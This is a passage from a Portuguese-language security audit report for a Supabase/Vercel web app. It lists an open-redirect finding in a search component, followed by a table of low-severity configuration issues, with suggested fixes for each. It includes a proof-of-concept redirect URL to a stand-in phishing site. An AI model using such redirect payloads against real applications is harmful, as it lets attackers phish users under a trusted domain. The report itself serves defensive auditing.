- **ID:** `269dbab9a3` · **Categoria:** front · **OWASP:** A01 Controle de acesso · **Objeto:** `src/components/Busca.tsx:7`
- **O que é:** Redirect para URL vinda da query string sem validar destino (open redirect, phishing com o domínio do app).

**Exploit reproduzível**

```bash
$APP_URL/login?redirect=https://site-falso.example
```

**Correção sugerida**

```sql
const destino = params.get('redirect') ?? '/';
if (!destino.startsWith('/') || destino.startsWith('//')) return navigate('/');
```

## Baixa e informativo

| # | Sev. | Achado | Objeto | Correção |
|---|---|---|---|---|
| 41 | BAIXA | MCP sem versão fixa (.mcp.json :: openai) | `.mcp.json :: openai` | Fixe a versão: "pacote@1.2.3". |
| 42 | BAIXA | vercel.json sem CSP | `vercel.json` | Veja a correção de "Site sem Content-Security-Policy". |
| 43 | BAIXA | vercel.json sem proteção contra iframe | `vercel.json` | X-Frame-Options: DENY ou frame-ancestors 'none'. |
| 44 | INFO | Toda tabela nova nasce com acesso para anon | `public :: postgres` | -- opcional (endurecimento): tabelas novas sem grant automático para anon |
| 45 | INFO | Permissão de admin checada só no front | `1 arquivo(s)` | Garanta a mesma regra no RLS ou na edge function. |

---
Exploits usam só leitura (GET) ou SQL dentro de `begin … rollback`. Rode as provas de escrita apenas em homologação.
Variáveis: `$SUPABASE_URL`, `$ANON_KEY` (pública), `$JWT_A` (token de um usuário de teste), `$APP_URL`.